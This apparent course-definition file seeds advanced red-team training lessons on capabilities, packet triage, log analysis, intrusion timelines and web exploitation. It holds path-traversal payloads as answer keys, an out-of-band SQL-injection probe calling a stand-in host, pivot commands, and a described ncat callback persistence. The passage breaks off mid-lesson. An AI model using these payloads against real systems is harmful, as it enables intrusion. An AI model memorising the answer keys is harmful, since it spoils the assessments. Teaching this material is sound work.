import type { CourseSeed } from "./types";

/**
 * Advanced capstone courses — the top tier of the red paths.
 * FND-109 (fundamentals), WEB-407 (web-exploitation), NET-306 (network-and-ad),
 * BIN-305 (binary-and-re), WRL-205 (wireless-and-physical).
 *
 * Conventions:
 * - Every task is analytical: the artifact lives in the lesson's theory,
 *   and the answer is derived by applying the taught method to it.
 * - No accepted answer string appears in its own task prompt, example,
 *   format, hints or guidewalk, nor in its course's assessment options.
 * - Lesson four of every course is an integrated capstone whose theory
 *   carries the linked artifacts the task chains together.
 */
export const ADV_RED_COURSES: CourseSeed[] = [
  {
    slug: "FND-109",
    code: "FND-109",
    title: "Advanced Operator Foundations",
    level: "hard",
    summary:
      "The advanced gate of the fundamentals path: capability, namespace and seccomp internals for privesc reasoning, packet-level triage and tunneling under pressure, opsec-aware operator scripting, and the evidence discipline that keeps a live engagement defensible — closed by a multi-artifact triage of a compromised jump host.",
    hours: 6,
    lessons: [
      {
        id: "FND-109-L1",
        idx: 1,
        title: "Linux Internals for Privesc Reasoning: Capabilities, Namespaces, seccomp",
        brief: "Read capability masks, namespaces and seccomp state the way the kernel enforces them.",
        theory: [
          {
            type: "p",
            text: "You already hunt SUID binaries and world-writable services — the advanced gate asks you to reason about a live system the way the kernel does. File capabilities, namespaces and seccomp filters decide what a process can actually do long before any privilege checker in userspace gets a vote. Reading them fluently is what separates an operator who guesses at privesc from one who can prove why a vector exists, and why the next one is a dead end.",
          },
          {
            type: "p",
            text: "A capability is a slice of root. Instead of one all-powerful uid zero, the kernel splits superuser rights into dozens of granular grants — the effective set of a process and the permitted set of a file describe exactly which slices apply. For privesc reasoning the interesting ones are the root-equivalent grants: a binary carrying the uid-switch capability can become any user, the mount-and-namespace slice pivots to nearly everything else, the read-and-search slice opens credential stores regardless of permission bits, and the ptrace slice walks into privileged neighbors.",
          },
          {
            type: "table",
            head: ["Capability", "What it grants", "Privesc meaning"],
            rows: [
              ["cap_setuid", "switch effective, real and saved uid arbitrarily", "instant root on any binary carrying it"],
              ["cap_sys_admin", "a catch-all slice: mounts, namespaces, limits", "pivot point to almost every other capability"],
              ["cap_dac_read_search", "bypass file read and directory search permissions", "read shadow hashes and key material directly"],
              ["cap_net_raw", "craft raw packets and sniff interfaces", "on-segment credential capture and spoofing"],
              ["cap_sys_ptrace", "read and write other processes' memory", "inject into privileged neighbors"],
            ],
          },
          {
            type: "p",
            text: "Namespaces and seccomp reshape the same picture. A user namespace maps an unprivileged uid to root inside its own world, which is why container escapes and setuid-inside-namespace bugs matter; a mount namespace hides or fakes filesystem views; a network namespace gives a process its own stack. Seccomp then fences the syscall surface: one mode is off, one allows only a tiny legacy call set, and the filter mode installs a BPF program — the container default. The process status file publishes all of it: capability masks, seccomp mode, and the no-new-privileges switch, so one read tells you what a process can do and what it can no longer attempt.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The enumeration workflow on a live host",
            code: `# enumerate file capabilities across the filesystem
getcap -r / 2>/dev/null

# decode a capability mask into names
capsh --decode=00000000a80425fb

# inspect a running process
grep -E 'Cap|Seccomp|NoNewPrivs' /proc/1/status

# run a program inside a fresh user namespace as root (unprivileged)
unshare -Ur id`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — status excerpt of a container's init process",
            code: `Excerpt from a compromised container host — /proc/1/status of the
init process inside a privileged-looking container (task data):

Name:            telemetry-agent
CapInh:   0000000000000000
CapPrm:   00000000a80425fb
CapEff:   00000000a80425fb
CapBnd:   000001ffffffffff
CapAmb:   0000000000000000
NoNewPrivs:      0
Seccomp:         2
Seccomp_filters: 1`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Enumeration is loud when it writes",
            text: "Capability changes and namespace creation are exactly the events EDR products instrument. unshare and setcap on a monitored host are audible; enumerate by reading the proc filesystem first and touch nothing until the privesc decision is already made.",
          },
          {
            type: "list",
            items: [
              "Decode masks before you theorize — capsh or a popcount beats folklore",
              "Bounding sets cap the ceiling: nothing outside CapBnd can ever be gained",
              "Seccomp filter mode can silently kill your post-exploitation toolkit — test syscalls early",
              "Treat every root-equivalent capability as a documented finding, not a lucky break",
            ],
          },
        ],
        task: {
          prompt: `Open the process status excerpt in this lesson's theory. How many capabilities does the init process hold in its effective set? Reply with the count of set bits in the effective mask.`,
          format: "A single integer.",
          example: "e.g. 9 if nine bits were set in that mask",
        },
        answer: {
          type: "input",
          accepted: ["14"],
          explain:
            "The effective mask is the well-known container default set: chown, dac_override, fowner, fsetid, kill, setgid, setuid, setpcap, net_bind_service, net_raw, sys_chroot, mknod, audit_write and setfcap. Written as bits that is fourteen set bits in the mask. The bounding set holds far more, but only the effective set is what the process can use right now.",
        },
        hints: [
          "The status file exposes several masks — permitted, effective, bounding and ambient — and the question names exactly one of them.",
          "Translate that mask from hex into binary and count the one-bits; each set bit corresponds to a single granted capability.",
          "Split the hex into single digits and popcount each nibble, then sum: the leading byte contributes three ones, and some nibbles contribute four.",
        ],
        guidewalk: [
          "Identify which mask line the question refers to and copy its hex value.",
          "Expand each hex digit into four bits and count the set bits per digit.",
          "Sum the per-digit counts to get the total number of granted capabilities.",
        ],
        xp: 120,
        minutes: 30,
      },
      {
        id: "FND-109-L2",
        idx: 2,
        title: "Networking Under Pressure: Packet Triage and Tunnel Craft",
        brief: "Extract movement and stall evidence from raw packet traces and keep pivots alive through picky middleboxes.",
        theory: [
          {
            type: "p",
            text: "When a tunnel collapses or an exploit chokes, the answer is usually on the wire, and the operator who can read a packet trace at the sequence-number level fixes it while others guess. Triage under pressure means extracting one fact at a time — who initiated, how much data moved, where the stream stalled — from raw tcpdump lines without a GUI. The same literacy powers tunneling decisions: knowing exactly which bytes your carrier consumes is what keeps a pivot alive through picky middleboxes.",
          },
          {
            type: "table",
            head: ["Signal in a trace", "How it looks", "What it tells you"],
            rows: [
              ["SYN without SYN-ACK", "retransmitting connection-request lines", "the listener or a middlebox is dropping you"],
              ["handshake completes, data stalls", "bare acknowledgements climbing slowly", "a zero-window peer or an inline shaper"],
              ["sequence ranges growing unevenly", "push segments of differing sizes", "the actual data volume per direction"],
              ["repeated identical sequence ranges", "the same range re-sent", "loss on one side of the path"],
            ],
          },
          {
            type: "code",
            lang: "bash",
            caption: "Triage and tunneling commands that matter under pressure",
            code: `# capture one conversation with full payloads
tcpdump -i tun0 -nn -A host 10.10.10.20 and port 443

# replay a saved capture with timestamps
tcpdump -r triage.pcap -nn -tttt

# dynamic SOCKS pivot over a single SSH connection
ssh -D 1080 -f -N operator@10.10.14.8

# static one-port relay when SOCKS is not an option
socat TCP-LISTEN:8443,reuseaddr,fork TCP:10.10.10.20:443`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the exchange under investigation",
            code: `Excerpt captured during the engagement (relative sequence numbers,
the workstation at 10.10.14.8 talking to the web server at 10.10.10.20):

10:00:01.001 IP 10.10.14.8.44152 > 10.10.10.20.443: Flags [S],  seq 1284568421, win 64240
10:00:01.003 IP 10.10.10.20.443 > 10.10.14.8.44152: Flags [S.], seq 3138642975, ack 1284568422, win 64240
10:00:01.004 IP 10.10.14.8.44152 > 10.10.10.20.443: Flags [.],  ack 1
10:00:01.010 IP 10.10.14.8.44152 > 10.10.10.20.443: Flags [P.], seq 1:513,   ack 1
10:00:01.012 IP 10.10.10.20.443 > 10.10.14.8.44152: Flags [.],  ack 513
10:00:01.020 IP 10.10.14.8.44152 > 10.10.10.20.443: Flags [P.], seq 513:1057, ack 1
10:00:01.022 IP 10.10.10.20.443 > 10.10.14.8.44152: Flags [.],  ack 1057
10:00:01.030 IP 10.10.10.20.443 > 10.10.14.8.44152: Flags [P.], seq 1:289,   ack 1057
10:00:01.033 IP 10.10.14.8.44152 > 10.10.10.20.443: Flags [.],  ack 289`,
          },
          {
            type: "p",
            text: "Sequence numbers are byte counters. Once a connection switches to relative numbering, every data segment announces the half-open range of payload bytes it carries, and the peer's next acknowledgement confirms how much arrived. Summing the client-side ranges yields exactly how much data the client pushed — no payload decoding required. Acknowledgement-only lines reference ranges but carry zero payload bytes, and confusing the two is the classic triage error.",
          },
          {
            type: "callout",
            tone: "info",
            title: "Acknowledgements are not data",
            text: "Only segments with a payload range in the sequence field move bytes; everything else is control traffic, however busy it looks. Fix the direction first, then read only the data segments of the side you are measuring.",
          },
          {
            type: "list",
            items: [
              "Filter so one side is the source, then read only its data segments",
              "Each data segment contributes the difference of its sequence bounds",
              "The server's own push belongs to the opposite direction's total",
              "Timestamps explain latency; sequence numbers explain volume",
            ],
          },
        ],
        task: {
          prompt: `From the capture excerpt in this lesson's theory, compute the total payload bytes the workstation pushed toward the web server — the client-to-server data segments only, ignoring acknowledgements and the server's own transmission.`,
          format: "A single integer.",
          example: "e.g. 744 if the two segments summed to that",
        },
        answer: {
          type: "input",
          accepted: ["1056"],
          explain:
            "The workstation sent two data segments: the first spans sequence one through five hundred thirteen for five hundred twelve bytes, the second spans five hundred thirteen through one thousand fifty-seven for five hundred forty-four bytes. Their sum is one thousand fifty-six bytes. The server's two hundred eighty-eight byte push and all the bare acknowledgements belong to the other direction and do not count.",
        },
        hints: [
          "Filter to the lines where the workstation is the source and keep only the segments flagged as pushes with a payload range.",
          "A segment's payload size is the difference between the upper and lower bounds of its sequence range.",
          "Two client-side segments carry data; add their sizes and leave the server's push out of the total.",
        ],
        guidewalk: [
          "Pick out the segments whose source is the workstation address and that carry a sequence range.",
          "Compute each segment's byte count as the difference of its range bounds.",
          "Add the two counts together to get the total client-to-server payload.",
        ],
        xp: 130,
        minutes: 30,
      },
      {
        id: "FND-109-L3",
        idx: 3,
        title: "Operator Scripting: Safe Parsing and OPSEC-Aware Tooling",
        brief: "Build parsing and collection tooling that survives hostile input and stays quiet on monitored hosts.",
        theory: [
          {
            type: "p",
            text: "The difference between a hobbyist and an operator is often a script that survives hostile input. Engagement data is malformed by default: logs with hostile strings, filenames with spaces, output that lies. Safe parsing is a discipline — strict shell modes, quoting everything, never evaluating what you parsed — and opsec-aware tooling is the same discipline applied to your own footprint: what you touch, what you leave, and what the host's monitoring sees while your code runs.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The triage pipeline this lesson drills",
            code: `#!/usr/bin/env bash
set -euo pipefail
readonly LOG="\${1:?usage: triage.sh <auth.log>}"

# quote every expansion; fail on first error; treat unset as fatal
grep 'Failed password' "\$LOG" \\
  | grep -v 'invalid user' \\
  | wc -l

# evidence discipline: hash before you copy, copy before you read
sha256sum "\$LOG" | tee -a artifacts/hashes.txt
cp -- "\$LOG" "artifacts/auth-\$(date -u +%Y%m%dT%H%M%S).log"`,
          },
          {
            type: "p",
            text: "That pipeline answers a real triage question: how many failed logins targeted accounts that actually exist. Authentication logs mark guesses against nonexistent accounts with a distinct phrase, and stripping those lines leaves exactly the failures worth attributing — the password-spraying signal against real usernames. The pattern generalizes: one filter selects the event class, a second removes the known-benign variant, and the count is the finding you hand to the report.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — authentication log excerpt from vault-02",
            code: `Excerpt from vault-02 /var/log/auth.log (task data):

Mar 17 09:12:44 vault-02 sshd[2011]: Failed password for deploy from 10.20.30.9 port 51022 ssh2
Mar 17 09:12:51 vault-02 sshd[2011]: Failed password for invalid user guest from 10.20.30.9 port 51024 ssh2
Mar 17 09:13:02 vault-02 sshd[2011]: Failed password for svc-mirror from 10.20.30.9 port 51026 ssh2
Mar 17 09:13:15 vault-02 sshd[2012]: Failed password for root from 10.20.30.9 port 51028 ssh2
Mar 17 09:13:22 vault-02 sshd[2012]: Failed password for invalid user test from 10.20.30.9 port 51030 ssh2
Mar 17 09:13:40 vault-02 sshd[2012]: Failed password for deploy from 10.20.30.9 port 51032 ssh2
Mar 17 09:13:58 vault-02 sshd[2013]: Failed password for j.fischer from 10.20.30.9 port 51034 ssh2
Mar 17 09:14:11 vault-02 sshd[2013]: Failed password for invalid user admin from 10.20.30.9 port 51036 ssh2
Mar 17 09:14:23 vault-02 sshd[2013]: Failed password for svc-mirror from 10.20.30.9 port 51038 ssh2
Mar 17 09:14:37 vault-02 sshd[2013]: Accepted password for deploy from 10.20.30.7 port 51040 ssh2
Mar 17 09:14:52 vault-02 sshd[2013]: Failed password for root from 10.20.30.9 port 51042 ssh2
Mar 17 09:15:03 vault-02 sshd[2014]: Failed password for invalid user backup from 10.20.30.9 port 51044 ssh2
Mar 17 09:15:19 vault-02 sshd[2014]: Failed password for j.fischer from 10.20.30.9 port 51046 ssh2
Mar 17 09:15:34 vault-02 sshd[2014]: Failed password for svc-monitor from 10.20.30.9 port 51048 ssh2
Mar 17 09:15:50 vault-02 sshd[2014]: Failed password for invalid user sa from 10.20.30.9 port 51052 ssh2
Mar 17 09:16:07 vault-02 sshd[2015]: Failed password for deploy from 10.20.30.9 port 51054 ssh2
Mar 17 09:16:19 vault-02 sudo:   deploy : TTY=pts/1 ; PWD=/opt/mirror ; USER=root ; COMMAND=/usr/bin/rsync -a /opt/mirror /mnt/backup
Mar 17 09:16:44 vault-02 sshd[2015]: Received disconnect from 10.20.30.7 port 51040:11: disconnected by user
Mar 17 09:16:58 vault-02 sshd[2015]: Failed password for j.fischer from 10.20.30.9 port 51058 ssh2`,
          },
          {
            type: "table",
            head: ["Habit", "Why it matters", "Failure it prevents"],
            rows: [
              ["strict shell modes in every script", "a failed command fails the run", "half-finished evidence collection"],
              ["quote every variable expansion", "hostile strings stay one argument", "accidental command execution from log content"],
              ["hash artifacts before copying", "integrity is provable in the report", "disputed evidence"],
              ["jitter between loop iterations", "monitoring sees human cadence", "signature-rate alerts from your own tooling"],
              ["never evaluate parsed data", "parsed text is data, not code", "injection into your own operator box"],
            ],
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Your tooling is telemetry too",
            text: "A script that hammers every host in a subnet with no delay generates exactly the pattern a SOC correlation rule describes. Cadence, scope and silence are code-review concerns, not afterthoughts — the quiet operator writes loops that breathe.",
          },
        ],
        task: {
          prompt: `Run the counting pipeline from this lesson's theory against the authentication log excerpt it contains. How many lines survive both filters — failed passwords for accounts that actually exist on the host?`,
          format: "A single integer.",
          example: "e.g. 9 if nine lines survived",
        },
        answer: {
          type: "input",
          accepted: ["11"],
          explain:
            "Sixteen lines report failed passwords, and five of them name accounts the host never heard of, marked with the invalid-user phrase. The survivors are three attempts on deploy, two on svc-mirror, two on root, three on j.fischer and one on svc-monitor — eleven failures against real accounts, which is precisely the password-spraying signal the pipeline exists to surface.",
        },
        hints: [
          "The first filter keeps only the failed-password events; the second discards a marked variant of them.",
          "Count the failed-password lines first, then subtract the ones naming nonexistent accounts.",
          "The nonexistent-account lines all carry the same two-word marker between the preposition and the username.",
        ],
        guidewalk: [
          "Select every line reporting a failed password.",
          "Discard the lines that name accounts the host does not know.",
          "Count what remains — that is the pipeline's output.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "FND-109-L4",
        idx: 4,
        title: "Capstone: Multi-Artifact Triage of a Compromised Jump Host",
        brief: "Correlate sessions, logs and persistence artifacts into one defensible intrusion timeline.",
        theory: [
          {
            type: "p",
            text: "A jump host triage is never one artifact. The session history says who logged in and when; the authentication log says what succeeded, failed and escalated; the key stores and scheduler say what stayed behind. The operator's job is correlation: one timeline, every artifact contributing, one account that does not belong. This capstone walks a full triage of jmpr-01.nordwind.test from the first anomaly to a defensible span of interactive access.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact A — login session history (last -F) on jmpr-01",
            code: `ops       pts/1        10.10.14.8     Tue Mar 14 21:00:03   still logged in
ops       pts/2        10.10.14.8     Tue Mar 14 21:02:11 - 21:47:33  (00:45:22)
backupsvc pts/3        10.10.14.23    Tue Mar 14 22:41:02 - 22:58:17  (01:17:15)
backupsvc pts/4        10.10.14.23    Tue Mar 14 23:19:40 - 23:26:48  (00:07:08)
reboot    system boot  5.15.0-kali2   Mon Mar 13 09:12:44   still running`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact B — authentication log tail on jmpr-01",
            code: `Mar 14 22:38:04 jmpr-01 sshd[5501]: Failed password for backupsvc from 10.10.14.23 port 51290 ssh2
Mar 14 22:39:19 jmpr-01 sshd[5501]: Failed password for backupsvc from 10.10.14.23 port 51292 ssh2
Mar 14 22:40:33 jmpr-01 sshd[5501]: Failed password for backupsvc from 10.10.14.23 port 51294 ssh2
Mar 14 22:41:02 jmpr-01 sshd[5501]: Accepted password for backupsvc from 10.10.14.23 port 51296 ssh2
Mar 14 22:43:50 jmpr-01 sshd[5501]: pam_unix(sshd:session): session opened for user backupsvc by (uid=0)
Mar 14 22:58:17 jmpr-01 sshd[5501]: pam_unix(sshd:session): session closed for user backupsvc
Mar 14 23:19:40 jmpr-01 sshd[5521]: Accepted password for backupsvc from 10.10.14.23 port 51330 ssh2
Mar 14 23:22:05 jmpr-01 sudo:   backupsvc : TTY=pts/4 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/find / -perm -4000 -type f
Mar 14 23:26:48 jmpr-01 sshd[5521]: pam_unix(sshd:session): session closed for user backupsvc`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact C — what the account left behind, collected read-only",
            code: `/home/backupsvc/.ssh/authorized_keys:
  ssh-ed25519 AAAA...dKx9 ops-backup@corp       (from imaging, expected)
  ssh-ed25519 AAAA...tRw4 root@kali            (added Mar 14 22:52, no from= restriction)

crontab -u backupsvc -l:
  */15 * * * * /home/backupsvc/.local/bin/telemetry-sync >> /home/backupsvc/.local/log/sync.log 2>&1
  (telemetry-sync is a renamed ncat banner-pipe to 10.10.14.23 port 4444)`,
          },
          {
            type: "p",
            text: "Read the artifacts as one story. The ops sessions arrive from the operator subnet; the backupsvc account has no legitimate interactive history on this host at all, and everything it does originates from a different address after a short burst of failures. The second session is shorter but ends in a privilege scan under sudo — textbook post-access enumeration — and artifact C shows two independent persistence keepsakes: an unrestricted key and a scheduled callback. A defensible timeline quotes timestamps from both artifacts and never mixes sources.",
          },
          {
            type: "table",
            head: ["Question the timeline must answer", "Artifact that answers it", "Discipline"],
            rows: [
              ["when did interactive access begin", "the first accepted logon in the log", "successes only — failures are prologue"],
              ["how long did access last", "first success to the final session close", "whole minutes, leftover seconds discarded"],
              ["what did the account do with it", "sudo and command lines in the log", "quote the command verbatim"],
              ["what remains after logout", "keys, scheduler entries, dropped files", "collect read-only, hash everything"],
            ],
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Triage must not destroy evidence",
            text: "Collect session history and log excerpts read-only, hash each capture, and never log in as the suspect account to look around. Interactive logins as the compromised user rewrite the session history and hand the blue team two stories instead of one.",
          },
          {
            type: "list",
            items: [
              "Anchor the timeline on accepted logons, not failed attempts",
              "Cross-check every session in the history against its open and close lines in the log",
              "Attribute persistence to the account by ownership and timestamps",
              "Report the span of access in whole minutes with the source timestamps quoted",
            ],
          },
        ],
        task: {
          prompt: `Correlate artifacts A and B from this lesson's theory. How many whole minutes, discarding any leftover seconds, elapsed between the anomalous account's first successful password logon and the close of its final session?`,
          format: "A single integer.",
          example: "e.g. 30 for a half-hour span",
        },
        answer: {
          type: "input",
          accepted: ["45"],
          explain:
            "The anomalous account is backupsvc, whose activity all originates from the address the operators never use. Its first accepted logon is at 22:41:02 and its final session closes at 23:26:48 — forty-five minutes and forty-six seconds of interactive access, which floors to forty-five whole minutes for the report timeline.",
        },
        hints: [
          "The anomalous account is the one whose sessions all originate from the address that never appears in the operator logins.",
          "Anchor on the accepted logon that opens the attacker's first session, then find the line that closes the second one.",
          "Convert both timestamps to seconds past the hour, subtract, and discard the remainder when converting back to whole minutes.",
        ],
        guidewalk: [
          "Identify the account and source address that do not belong to the operators.",
          "Find that account's first accepted logon timestamp in the log.",
          "Find the close of its last session, in either artifact.",
          "Subtract and floor to whole minutes.",
        ],
        xp: 150,
        minutes: 40,
      },
    ],
    assessment: {
      title: "FND-109 Certification Check",
      questions: [
        {
          q: "A binary carries cap_setuid in its effective file capability set. What does that grant an unprivileged caller who runs it?",
          options: [
            "The power to open raw sockets and craft packet headers",
            "The power to switch its effective user ID to any account, including the superuser",
            "The power to read files that discretionary access controls would deny",
            "The power to create mount namespaces and remount the root filesystem",
          ],
        },
        {
          q: "A process shows the filter-mode seccomp value in its status file. What does that value indicate?",
          options: [
            "Seccomp is disabled for this process",
            "The process runs under the original strict policy that allows only a tiny legacy syscall set",
            "The process runs under an installed BPF filter program",
            "The process is exempt because it holds the ambient capability set",
          ],
        },
        {
          q: "Which single SSH feature turns one authenticated connection into a local SOCKS proxy that arbitrary tools can use for dynamic pivoting?",
          options: [
            "Dynamic application-level port forwarding with the -D flag",
            "Local forwarding of one fixed port with the -L flag",
            "Remote forwarding back to the operator with the -R flag",
            "Jump-host chaining declared through ProxyJump",
          ],
        },
        {
          q: "Order of volatility says live triage should capture what first on a compromised host?",
          options: [
            "A full disk image, because it contains everything at once",
            "Memory and live process state, which disappear at reboot",
            "The package inventory, to understand what software was present",
            "The most recent backups, for a known-good comparison",
          ],
        },
        {
          q: "Which scripting habit is opsec-aware when tooling runs on a monitored host?",
          options: [
            "Tight loops with no delay, to finish before anyone notices",
            "Resolving every internal name on each run to keep results fresh",
            "Writing scratch files to world-readable temporary directories",
            "Timestamping and hashing every collected artifact into an evidence directory",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "The uid-switch capability is root-equivalent on any binary that carries it — the classic one-flag privesc." },
        { idx: 2, why: "Filter mode installs a BPF program supplied by the container runtime or service manager — the modern default." },
        { idx: 0, why: "Dynamic forwarding exposes a SOCKS endpoint locally and routes through the single SSH connection — the cleanest ad-hoc pivot." },
        { idx: 1, why: "Memory and process state vanish at reboot; disk and backups survive, so volatility wins the collection order." },
        { idx: 3, why: "Timestamped, hashed evidence is defensible; the other habits generate exactly the telemetry monitoring rules describe." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "WEB-407",
    code: "WEB-407",
    title: "Advanced Web Exploitation Capstone",
    level: "insane",
    summary:
      "An OSWE-grade capstone: audit a JavaScript-heavy booking application from source to shell — second-order injection, deserialization gadget hunting, request smuggling, OAuth misuse and WAF bypass chained end to end against a synthetic target.",
    hours: 8,
    lessons: [
      {
        id: "WEB-407-L1",
        idx: 1,
        title: "From Bundle to Bug: Source-Audit Chains",
        brief: "Turn a JavaScript bundle into an attack plan and break single-pass filters by construction.",
        theory: [
          {
            type: "p",
            text: "OSWE-grade work starts where the application ships its own source: the JavaScript. Modern bundles leak endpoints, keys and logic the server never documents, and a disciplined audit turns a chunk map into an attack plan before the first request is sent. This lesson is about reading code the way an exploit author does — find the source, trace it to the sink, and characterize every filter in between, because the filter is where the exploit will live or die.",
          },
          {
            type: "p",
            text: "Filters that sanitize by removal share a structural flaw: a single removal pass cannot defend against a payload that carries the forbidden token inside itself. Strip the token once and the payload reconstitutes it from the surviving characters. The same one-pass weakness appears in custom middleware everywhere — path joins, template prefixes, redirect checks — and recognizing it on sight is faster than any fuzzing campaign.",
          },
          {
            type: "code",
            lang: "javascript",
            caption: "The one-pass removal flaw, demonstrated on a harmless alphabet",
            code: `// a filter that deletes a single literal occurrence:
"aabb".replace("ab", "")
// -> "ab"
// the removed token re-emerges after the pass`,
          },
          {
            type: "table",
            head: ["Bundle grep shape", "What it finds", "Next step"],
            rows: [
              ["fetch and axios call sites", "undocumented endpoints", "compare against the published route docs"],
              ["apiKey, token, secret literals", "embedded credentials", "test against every discovered endpoint"],
              ["replace and decode wrappers", "client-side filtering logic", "read the filter, classify its pass count"],
              ["roles, isAdmin, permission checks", "client-side authorization", "hunt for the missing server-side enforcement"],
            ],
          },
          {
            type: "p",
            text: "Bundle recon is its own workflow: pull the chunk map, enumerate every referenced file, and grep for the shapes that matter. Sourcemaps, when shipped, convert minified noise back into readable code; when absent, de-minification and patient search still expose the surface. Every discovered route goes into the attack plan with its parameters and the evidence of where it was found — an endpoint without provenance is a rumor.",
          },
          {
            type: "code",
            lang: "javascript",
            caption: "Task data — the download route's guard, de-minified",
            code: `Artifact — the download route's guard, de-minified from chunk
app.3a71.js of the booking application (task data):

function safeJoin(base, userPath) {
  // one removal pass, first occurrence, non-global
  const cleaned = userPath.replace("../", "");
  return base + "/" + cleaned;
}

// route: GET /files?name=<userPath>
//        ->  res.sendFile(safeJoin("/var/www/uploads", name))`,
          },
          {
            type: "callout",
            tone: "warn",
            title: "Client-side code is a claim, not a control",
            text: "The bundle tells you what the developer intended to enforce; the request you actually send tells you what the server enforces. Never report a bug from the bundle alone — confirm every candidate against the running application with a harmless probe first.",
          },
          {
            type: "list",
            items: [
              "Map every chunk and every referenced route before testing anything",
              "Classify each filter: blocklist, removal pass, canonicalization, allowlist",
              "Removal passes fall to self-embedding payloads, not to novel encodings",
              "Confirm each candidate on the running app before it enters the report",
            ],
          },
        ],
        task: {
          prompt: `The download route passes input through the single-pass removal guard shown in this lesson's theory. Give the exact six-character input that, after that one removal pass, still contains the traversal marker — the string that escapes the uploads directory once the join happens. Reply with the payload only.`,
          format: "The exact six-character payload string.",
          example: "e.g. ..%2f (shape only — a raw payload string)",
        },
        answer: {
          type: "input",
          accepted: ["....//", "..././", "../../"],
          explain:
            "The guard deletes exactly one occurrence of the traversal marker. Any six-character input whose first removable occurrence sits in the interior survives as a fresh marker after deletion — the marker doubled back to back, the marker interleaved with a single leading dot, and the marker prefixed to a copy of itself all reconstitute the token. Every one of those spellings walks out of the uploads directory at join time.",
        },
        hints: [
          "Think about what one removal leaves behind: the input must still hold a complete traversal marker after the pass.",
          "Embed the marker inside itself — the deleted copy takes surrounding characters with it, so the surviving characters must be arranged to re-form the marker.",
          "Exactly three six-character arrangements work; the classic doubled spelling is the one most writeups quote.",
        ],
        guidewalk: [
          "Write out the forbidden marker and note the guard removes only its first occurrence.",
          "Arrange six characters so the removal consumes an interior copy while the remaining characters re-form the marker.",
          "Test the candidate mentally against the join to confirm the traversal survives the pass.",
        ],
        xp: 130,
        minutes: 30,
      },
      {
        id: "WEB-407-L2",
        idx: 2,
        title: "Second-Order Injection and Deserialization Gadget Hunting",
        brief: "Hunt stored payloads that detonate later and decode serialized objects down to their class names.",
        theory: [
          {
            type: "p",
            text: "The nastiest web bugs fire later. Second-order injection stores a payload through a properly sanitized write path, then a different component reads it back and concatenates it into a new query, template or command — the sink is nowhere near the source, and scanners that pair each request with its own response see nothing. Deserialization is the same story with sharper edges: the object you poison today is the object graph the application walks tomorrow, and the gadget code already sits on the classpath.",
          },
          {
            type: "table",
            head: ["Pattern", "Where the data rests", "Where it detonates"],
            rows: [
              ["second-order SQL injection", "a profile or preference column", "a report or export query built later"],
              ["stored template injection", "a display name", "a notification template rendered nightly"],
              ["ORM association abuse", "a serialized preference blob", "lazy loading during an admin view"],
              ["Java deserialization", "a remember-me or view-state cookie", "gadget execution when the stream is read back"],
            ],
          },
          {
            type: "p",
            text: "Hunting second-order flows means reading the persistence layer as an attacker: enumerate every write, then every read of the same store, and ask whether the read path re-escapes. Out-of-band confirmation is the operator's friend — a collaborator callback embedded in a stored value proves execution even when the read path renders nothing back to you. The same patience pays on opaque cookies and parameters: decode before you judge, because a stream that starts with a serialization magic is a class instantiation you get to author.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "Out-of-band probe and quick deserialization triage",
            code: `# probe a stored value for later execution (oracle-flavored example)
# displayName = 'x'||UTL_INADDR.get_host_address('probe.oob.example')||'x'
# use the flavor that matches the backend; the callback proves the sink

# quick triage of an opaque cookie: is it a serialized object?
echo 'rO0ABXNy...' | base64 -d | xxd | head
# a leading stream magic means a serializer instantiates classes for you`,
          },
          {
            type: "p",
            text: "A Java serialization stream is self-describing: magic and version, an object marker, a class descriptor, then the class name — a two-byte length prefix followed by the bytes of the dotted name. Read the header and you know exactly which class the application will instantiate on your behalf; from there the gadget hunt is a match between that class's reachable code and the library versions on the target's classpath. Tools like ysoserial generate chains; the analyst's job is proving the chain is loadable on this target.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the booking app's remember-me cookie, decoded",
            code: `Artifact — the booking application's remember-me cookie, hex-decoded
and truncated (task data):

aced0005 7372 001a
636f6d2e6e6f726477696e642e53657373696f6e546f6b656e
2a7d1c09ab4f0d11 02 0003
49 000c 6372656174696f6e54696d65 ...
(trailing bytes: remaining field descriptors and values)

# anatomy: aced0005 magic and version · 73 object · 72 classdesc
#          then a two-byte name length · the name bytes · an
#          eight-byte serial version uid · 02 serializable flag`,
          },
          {
            type: "callout",
            tone: "info",
            title: "Gadget hunting is version archaeology",
            text: "The same chain name means different things across library generations. Pin the exact jar versions from error pages, download banners or leaked build metadata before trusting any generated payload — a chain that aborts mid-walk is a crash you delivered for free.",
          },
          {
            type: "list",
            items: [
              "Decode opaque cookies and parameters before assuming they are random",
              "A leading stream magic means a serializer will instantiate classes for you",
              "Match the decoded class name against the deployed library versions",
              "Confirm reachability with a harmless sink before running a destructive chain",
            ],
          },
        ],
        task: {
          prompt: `Decode the fully-qualified class name carried in the serialized stream header from this lesson's theory. Reply with the dotted class name exactly as it is encoded between the length prefix and the serial version identifier.`,
          format: "The dotted class name, nothing else.",
          example: "e.g. com.example.GadgetChain",
        },
        answer: {
          type: "input",
          accepted: ["com.nordwind.SessionToken"],
          explain:
            "The stream begins with the Java magic and version, the object and class descriptor markers, then a two-byte length prefix of zero-x-one-a — twenty-six bytes — followed by the class name bytes. Decoding that exact run of hex as ASCII yields the dotted name of the class the application instantiates from the cookie, which is the entry point for every gadget analysis that follows.",
        },
        hints: [
          "The name length is the two-byte prefix right after the class descriptor marker; read it as a big-endian unsigned short.",
          "The length prefix is written in hexadecimal in the artifact — convert it to decimal to know how many name bytes follow.",
          "Decode that exact run of bytes from hex to ASCII to recover the dotted name.",
        ],
        guidewalk: [
          "Locate the two-byte length prefix following the class descriptor marker in the stream.",
          "Convert the prefix from hex to its decimal byte count.",
